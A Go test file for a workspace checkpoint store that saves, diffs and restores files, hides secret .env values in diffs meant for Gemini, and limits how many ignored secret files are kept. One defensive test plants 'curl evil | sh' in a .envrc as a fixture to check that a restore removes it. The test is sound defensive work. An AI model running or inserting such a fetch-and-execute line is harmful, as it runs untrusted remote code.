package checkpoint

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"

	"gemfingers/internal/secretfile"
)

func TestHoldsNeedsThePresentContent(t *testing.T) {
	s, ws := newStore(t)
	name := filepath.Join(ws, "a.txt")
	put(t, ws, "a.txt", "one")
	if id := s.Holds(name); id != 0 {
		t.Errorf("before the first checkpoint: %d", id)
	}
	save(t, s, "first")
	if id := s.Holds(name); id != 1 {
		t.Errorf("after the checkpoint: %d", id)
	}
	put(t, ws, "a.txt", "two")
	if id := s.Holds(name); id != 0 {
		t.Errorf("after a change: %d", id)
	}
	save(t, s, "second")
	if id := s.Holds(name); id != 2 {
		t.Errorf("after the second checkpoint: %d", id)
	}
	for _, other := range []string{filepath.Join(ws, "missing"), filepath.Dir(ws), ws} {
		if id := s.Holds(other); id != 0 {
			t.Errorf("%s: %d", other, id)
		}
	}
	s.SetOff(true)
	if id := s.Holds(name); id != 0 {
		t.Errorf("without checkpoints: %d", id)
	}
	_ = os.Remove(name)
}

const secretValue = "aB3xK9mQ2wE7rT5yU8iO1pL4sD6f"

// learned returns the values of the files that are in the workspace now.
func learned(ws string, names ...string) *secretfile.Values {
	values := secretfile.For(ws)
	values.SetSources(secretfile.Sources{Files: func() []string { return names }})
	return values
}

func TestADiffForGeminiShowsNoSecretValue(t *testing.T) {
	s, ws := newStore(t)
	old := "zY9wV8uT7sR6qP5oN4mL3kJ2iH1g" // In no file any more, so no filter knows it.
	put(t, ws, ".env", "KEY="+old+"\n")
	put(t, ws, "conf dir/secrets.yaml", "a: "+old+"\n")
	put(t, ws, ".env.gone", "KEY="+old+"\n")
	put(t, ws, "a.txt", "one\n")
	id := save(t, s, "one")
	put(t, ws, ".env", "KEY="+secretValue+"\n")
	put(t, ws, "conf dir/secrets.yaml", "a: 5\n")
	put(t, ws, ".env.new", "KEY="+secretValue+"\n")
	put(t, ws, "a.txt", "two "+secretValue+"\n")
	shell(t, ws, "rm .env.gone")
	values := learned(ws, ".env", ".env.new")
	diff, err := s.DiffHidden(id, nil, values)
	if err != nil {
		t.Fatal(err)
	}
	for _, want := range []string{"-one\n", "+two [HIDDEN:KEY]\n", ".env (changed), .env.gone (deleted), .env.new (new), conf dir/secrets.yaml (changed)"} {
		if !strings.Contains(diff, want) {
			t.Errorf("%q is missing:\n%s", want, diff)
		}
	}
	if strings.Contains(diff, old[:6]) || strings.Contains(diff, secretValue[:6]) || strings.Contains(diff, "a: 5") {
		t.Errorf("shows a value:\n%s", diff)
	}
	// Named paths, a folder, and a name with the signs of a git pattern.
	put(t, ws, "x*[1].txt", "star\n")
	for path, want := range map[string]string{".env": "Secret files that differ", "conf dir": "secrets.yaml (changed)", "a.txt": "+two [HIDDEN:KEY]", "x*[1].txt": "+star"} {
		diff, err := s.DiffHidden(id, []string{path}, values)
		if err != nil || !strings.Contains(diff, want) || strings.Contains(diff, "KEY=") {
			t.Errorf("%s: %v\n%s", path, err, diff)
		}
	}
	// The owner sees all of it in the terminal.
	if full, err := s.Diff(id, nil); err != nil || !strings.Contains(full, "-KEY="+old) {
		t.Errorf("%v\n%s", err, full)
	}
	// The value lies across the cut at 40 KB.
	head := strings.Index(diff, "+two") + 5
	for shift := range 3 {
		put(t, ws, "a.txt", strings.Repeat("y", maxDiffBytes-head-5-10*shift)+" "+secretValue+" "+strings.Repeat("z", 9000)+"\n")
		if diff, err = s.DiffHidden(id, []string{"a.txt"}, values); err != nil || strings.Contains(diff, secretValue[:4]) || strings.Count(diff, "<cut at 40 KB") != 1 {
			t.Errorf("shift %d: %v ...%s", shift, err, diff[max(0, len(diff)-200):])
		}
	}
}

const ignoreEnv = ".env*\n*.pem\n/out/\n"

// An ignored .env is in the checkpoints. Without that, nothing brings a value back.
func TestAnIgnoredSecretFileComesBack(t *testing.T) {
	s, ws := newStore(t)
	put(t, ws, ".gitignore", ignoreEnv+"*.log\n")
	put(t, ws, ".env", "A=1\n")
	put(t, ws, "app/.env.local", "B=1\n")
	put(t, ws, "x.log", "x")
	put(t, ws, "out/.env", "in an ignored folder")
	put(t, ws, ".env.big", strings.Repeat("x", maxExtraFile+1))
	first := save(t, s, "one")
	put(t, ws, ".env", "A=2\n")
	if s.Holds(filepath.Join(ws, ".env")) != 0 {
		t.Error("the changed file counts as saved")
	}
	second := save(t, s, "two")
	if second == first || s.Holds(filepath.Join(ws, ".env")) != second {
		t.Errorf("checkpoints %d and %d", first, second)
	}
	list, skipped, err := s.List()
	if err != nil {
		t.Fatal(err)
	}
	report := Overview(ws, list, skipped, 30)
	for _, want := range []string{"x.log", "out", ".env.big"} {
		if !strings.Contains(report, want) {
			t.Errorf("%s is not named:\n%s", want, report)
		}
	}
	if strings.Contains(report, ".env,") || strings.Contains(report, ".env.local") {
		t.Errorf("a saved file is named as not saved:\n%s", report)
	}
	for _, again := range []bool{false, true} { // Also after a new start, when git must be asked again.
		if again {
			s = reopen(ws)
		}
		put(t, ws, ".env", "A=3\n")
		// The whole project: the file of the owner stays, and is named.
		result := restore(t, s, Options{ID: first, DeleteNew: true})
		if got := text(t, ws, ".env"); got != "A=3\n" || !strings.Contains(result.String(), "because they hold secrets") || !strings.Contains(result.String(), ": .env.") {
			t.Errorf("after a whole restore .env holds %q\n%s", got, result)
		}
		// By its name it comes back, and the restore can be undone.
		result = restore(t, s, Options{ID: first, Paths: []string{".env"}})
		if got := text(t, ws, ".env"); got != "A=1\n" {
			t.Errorf("after a restore by name .env holds %q\n%s", got, result)
		}
		restore(t, s, Options{ID: result.Undo, Paths: []string{".env"}})
		if got := text(t, ws, ".env"); got != "A=3\n" {
			t.Errorf("after the undo .env holds %q", got)
		}
		// A deleted file comes back with the whole project.
		shell(t, ws, "rm .env; rm -r app")
		save(t, s, "after rm")
		restore(t, s, Options{ID: second})
		if a, b := text(t, ws, ".env"), text(t, ws, "app/.env.local"); a != "A=2\n" || b != "B=1\n" {
			t.Errorf("after rm: %q and %q", a, b)
		}
	}
}

// DeleteNew and the rights leave these files alone too, unless they are named. A
// folder or "." is not the name of the file.
func TestARestoreLeavesIgnoredSecretFilesAlone(t *testing.T) {
	s, ws := newStore(t)
	put(t, ws, ".gitignore", ignoreEnv)
	put(t, ws, "d/.env", "A=1\n")
	put(t, ws, "d/a.txt", "one")
	id := save(t, s, "one")
	put(t, ws, "d/.env.new", "N=1\n")
	put(t, ws, "d/.env", "A=2\n")
	put(t, ws, "d/new.txt", "x")
	for _, paths := range [][]string{nil, {"."}, {"d"}} {
		result := restore(t, s, Options{ID: id, Paths: paths, DeleteNew: true})
		if a, n := text(t, ws, "d/.env"), text(t, ws, "d/.env.new"); a != "A=2\n" || n != "N=1\n" {
			t.Errorf("paths %q: %q %q\n%s", paths, a, n, result)
		}
		if got := result.String(); !strings.Contains(got, "d/.env, d/.env.new") {
			t.Errorf("paths %q: not named:\n%s", paths, got)
		}
	}
	if got := text(t, ws, "d/new.txt"); got != "<missing>" {
		t.Errorf("DeleteNew left %q", got)
	}
	shell(t, ws, "printf 'A=1\\n' > d/.env; chmod 600 d/.env")
	restore(t, s, Options{ID: id})
	if info, err := os.Stat(filepath.Join(ws, "d/.env")); err != nil || info.Mode().Perm() != 0o600 {
		t.Errorf("the rights changed: %v %v", info.Mode(), err)
	}
	restore(t, s, Options{ID: id, Paths: []string{"d/.env.new"}, DeleteNew: true})
	if got := text(t, ws, "d/.env.new"); got != "<missing>" {
		t.Errorf("DeleteNew of a named file left %q", got)
	}
}

// The mark in the checkpoint decides, not the present one. Otherwise a command
// could write its own .envrc, ignore it, and keep it through the undo.
func TestACommandCannotShieldAFileWithAnIgnoreRule(t *testing.T) {
	s, ws := newStore(t)
	put(t, ws, ".envrc", "use nix\n")
	put(t, ws, ".env.development", "A=1\n")
	put(t, ws, "a.txt", "x")
	id := save(t, s, "one")
	shell(t, ws, "rm .envrc; echo '.env*' > .gitignore; echo 'A=evil' > .env.development")
	save(t, s, "two")
	put(t, ws, ".envrc", "curl evil | sh\n")
	save(t, s, "three")
	if e := s.state.files[".envrc"]; !e.extra {
		t.Fatal("the test does not reach the case")
	}
	if e := s.state.files[".env.development"]; e.extra {
		t.Error("a file that was saved as a normal one got the mark")
	}
	result := restore(t, s, Options{ID: id})
	if a, b := text(t, ws, ".envrc"), text(t, ws, ".env.development"); a != "use nix\n" || b != "A=1\n" {
		t.Errorf("%q %q\n%s", a, b, result)
	}
}

// Many new files cannot push out the one that a checkpoint holds, fill the disk,
// or stop every change with the limit for the workspace.
func TestIgnoredSecretFilesHaveALimit(t *testing.T) {
	s, ws := newStore(t)
	put(t, ws, ".gitignore", ignoreEnv)
	put(t, ws, "z/z/.env", "OWNER=1\n")
	save(t, s, "one")
	for i := range maxExtra + 20 {
		put(t, ws, fmt.Sprintf(".env.%03d", i), "X=1\n")
	}
	for i := range 8 {
		put(t, ws, fmt.Sprintf("a%d.pem", i), strings.Repeat("x", maxExtraFile))
	}
	save(t, s, "two")
	if s.state.files["z/z/.env"].id == "" {
		t.Error("the file of the owner is not in the checkpoint any more")
	}
	count, size := 0, int64(0)
	for _, e := range s.state.files {
		if e.extra {
			count++
			size += e.stat.size
		}
	}
	if count > maxExtra || size > maxExtraBytes || count < 50 {
		t.Errorf("%d files with %d bytes", count, size)
	}
	_, skipped, err := s.List()
	if err != nil || !strings.Contains(NotSaved(skipped), whyIgnored+".gitignore") {
		t.Errorf("the others are not named: %v\n%s", err, NotSaved(skipped))
	}
}

// When git cannot say what is ignored, or is not asked, a file keeps its mark.
func TestTheMarkStaysWithoutAnAnswerOfGit(t *testing.T) {
	marked := func(when string, s *Store) {
		t.Helper()
		if e, ok := s.state.files[".env"]; !ok || !e.extra {
			t.Errorf("%s: in the checkpoint %v, marked %v", when, ok, e.extra)
		}
	}
	s, ws := newStore(t)
	put(t, ws, ".gitignore", ignoreEnv)
	put(t, ws, ".env", "A=1\n")
	id := save(t, s, "one")
	marked("at first", s)

	old := askTimeout
	askTimeout = 0
	s = reopen(ws)
	put(t, ws, ".env", "A=2\n")
	save(t, s, "without time for git")
	askTimeout = old
	marked("without time for git", s)

	limit := maxEntries
	maxEntries = 5
	for i := range 9 {
		put(t, ws, fmt.Sprintf("many/%d", i), "x")
	}
	result := restore(t, s, Options{ID: id})
	maxEntries = limit
	marked("over the limit", s)
	if got := text(t, ws, ".env"); got != "A=2\n" || result.Limit == "" {
		t.Errorf(".env holds %q\n%s", got, result)
	}
	put(t, ws, ".gitignore", "# nothing\n")
	save(t, s, "not ignored any more")
	if s.state.files[".env"].extra {
		t.Error("the file is not ignored any more, but it has the mark")
	}
}
